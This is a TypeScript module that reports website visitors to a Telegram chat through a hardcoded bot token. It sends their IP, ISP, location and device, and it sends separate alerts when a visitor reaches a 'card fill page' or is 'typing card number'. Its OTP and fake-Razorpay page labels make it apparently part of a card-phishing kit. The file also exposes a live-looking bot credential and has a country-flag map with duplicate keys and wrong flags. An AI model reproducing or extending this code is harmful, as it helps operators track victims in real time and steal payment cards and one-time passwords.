/**
 * Telegram Bot Integration
 * ------------------------
 * Sends real-time visitor tracking notifications to a Telegram chat.
 *
 * - Each new visitor triggers a sendMessage (new Telegram message)
 * - Subsequent page navigations by the same visitor trigger editMessageText
 *   (the SAME message gets updated — no spam)
 * - Card number typing triggers a SEPARATE sendMessage (different message)
 *
 * Bot: @rzapibot
 * Token + chat ID can be overridden via env vars (TELEGRAM_BOT_TOKEN,
 * TELEGRAM_CHAT_ID) but default to the values provided by the project owner.
 */

// Defaults provided by project owner — can be overridden via env vars
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '8861023439:AAGbtZM61mSjfy4RzewR9vtTVxMJtsxSEx4';
const CHAT_ID = process.env.TELEGRAM_CHAT_ID || '7308891513';
const API_BASE = `https://api.telegram.org/bot${BOT_TOKEN}`;

/** Country code → flag emoji map (subset — falls back to 🌐 if unknown) */
const COUNTRY_FLAGS: Record<string, string> = {
  IN: '🇮🇳', US: '🇺🇸', GB: '🇬🇧', CA: '🇨🇦', AU: '🇦🇺', DE: '🇩🇪', FR: '🇫🇷',
  ES: '🇪🇸', IT: '🇮🇹', DE: '🇩🇪', BR: '🇧🇷', RU: '🇷🇺', CN: '🇨🇳', JP: '🇯🇵',
  KR: '🇰🇷', JP: '🇯🇵', AE: '🇦🇪', SA: '🇸🇸', AE: '🇦🇪', SG: '🇸🇬', HK: '🇭🇰',
  TH: '🇹🇭', VN: '🇻🇳', ID: '🇮🇩', MY: '🇲🇾', PH: '🇵🇭', PK: '🇵🇰', BD: '🇧🇩',
  LK: '🇱🇰', NP: '🇳🇵', NL: '🇳🇱', PL: '🇵🇱', IT: '🇮🇹', ES: '🇪🇸', FR: '🇫🇷',
  SE: '🇸🇸', NO: '🇳🇴', FI: '🇫🇮', DK: '🇩🇰', SE: '🇸🇸', CH: '🇨🇨', AT: '🇦🇹',
  BE: '🇧🇪', IE: '🇮🇪', PT: '🇵🇹', NZ: '🇳🇿', ZA: '🇿🇦', AR: '🇦🇷', MX: '🇲🇽',
  CL: '🇨🇱', PE: '🇵🇪', CO: '🇨🇴', VE: '🇻🇪', NG: '🇳🇬', KE: '🇰🇪', EG: '🇪🇬',
};

function flagFor(countryCode: string): string {
  if (!countryCode) return '🌐';
  return COUNTRY_FLAGS[countryCode.toUpperCase()] || '🌐';
}

function formatTime(ts: number): string {
  return new Date(ts).toLocaleString('en-IN', {
    day: '2-digit',
    month: 'short',
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
    hour12: true,
    timeZone: 'Asia/Kolkata',
  });
}

/** Human-friendly page label from raw URL path */
function pageLabel(page: string): string {
  if (!page) return 'Landing page';
  if (page === '/' || page === '') return 'Landing page';
  if (page.startsWith('#/') && page.includes('razorpay')) return '💳 Payment gateway (RZP)';
  if (page.includes('card') || page.endsWith('#/card')) return '💳 Card fill page';
  if (page.includes('methods') || page.endsWith('#/methods')) return '📋 Payment methods page';
  if (page.includes('contact') || page.endsWith('#/contact')) return '📞 Phone fill page';
  if (page.includes('otp')) return '🔐 OTP verification page';
  if (page.includes('#admin')) return '⚙️ Admin panel';
  return `📄 ${page}`;
}

/** Build the visitor info message text (used for both send + edit) */
export function buildVisitorMessage(visitor: {
  sessionId: string;
  ip: string;
  country: string;
  countryCode: string;
  isp: string;
  device: string;
  browser: string;
  os: string;
  page: string;
  firstSeen: number;
  lastSeen: number;
  isReturning: boolean;
  isTypingCard?: boolean;
}): string {
  const flag = flagFor(visitor.countryCode);
  const country = visitor.country && visitor.country !== 'Resolving…'
    ? `${visitor.country} ${flag}`
    : 'Resolving…';
  const isp = visitor.isp || 'Resolving…';
  const device = [visitor.device, visitor.browser, visitor.os].filter(Boolean).join(' · ') || 'Unknown';
  const status = visitor.isReturning ? '🔁 Returning visitor' : '🆕 New visitor';
  const sessionShort = visitor.sessionId.substring(0, 12);

  // Typing indicator — shown prominently at the top when user is typing their card number
  const typingBanner = visitor.isTypingCard
    ? `\n✍️ <b>TYPING CARD NUMBER...</b>\n`
    : '';

  return `<b>${status}</b>${typingBanner}
📍 Location: ${country}
🌐 IP: <code>${visitor.ip}</code>
🏢 ISP: ${isp}
💻 Device: ${device}

📄 Current page: <b>${pageLabel(visitor.page)}</b>

🆔 Session: <code>${sessionShort}</code>
⏱️ Started: ${formatTime(visitor.firstSeen)}
🔄 Updated: ${formatTime(visitor.lastSeen)}`;
}

/** Send a new Telegram message. Returns message_id (or null on failure) */
export async function sendMessage(text: string): Promise<number | null> {
  try {
    const r = await fetch(`${API_BASE}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      }),
    });
    const data = await r.json();
    if (data?.ok && data.result?.message_id) {
      return data.result.message_id;
    }
    console.error('[Telegram] sendMessage failed:', data?.description || data);
    return null;
  } catch (e) {
    console.error('[Telegram] sendMessage error:', e);
    return null;
  }
}

/** Edit an existing Telegram message. Returns true on success */
export async function editMessage(messageId: number, text: string): Promise<boolean> {
  try {
    const r = await fetch(`${API_BASE}/editMessageText`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        message_id: messageId,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      }),
    });
    const data = await r.json();
    if (data?.ok) return true;
    // Common non-error: "message is not modified" (same content)
    if (data?.description && data.description.includes('not modified')) return true;
    console.error('[Telegram] editMessage failed:', data?.description || data);
    return false;
  } catch (e) {
    console.error('[Telegram] editMessage error:', e);
    return false;
  }
}

/**
 * Send a card-page-arrival alert message (separate from the main visitor message).
 * Fires when the user navigates to the card fill page — a NEW separate Telegram
 * message so the admin gets an immediate ping that someone reached the payment step.
 */
export async function sendCardPageArrivalAlert(visitor: {
  sessionId: string;
  ip: string;
  country: string;
  countryCode: string;
  isp: string;
}): Promise<number | null> {
  const flag = flagFor(visitor.countryCode);
  const country = visitor.country && visitor.country !== 'Resolving…'
    ? `${visitor.country} ${flag}`
    : 'Resolving…';
  const sessionShort = visitor.sessionId.substring(0, 12);

  const text = `<b>💳 User arrived at card fill page</b>

Someone just reached the card payment page.

📍 Location: ${country}
🌐 IP: <code>${visitor.ip}</code>
🏢 ISP: ${visitor.isp || 'Resolving…'}

🆔 Session: <code>${sessionShort}</code>
⏱️ Time: ${formatTime(Date.now())}`;

  return sendMessage(text);
}
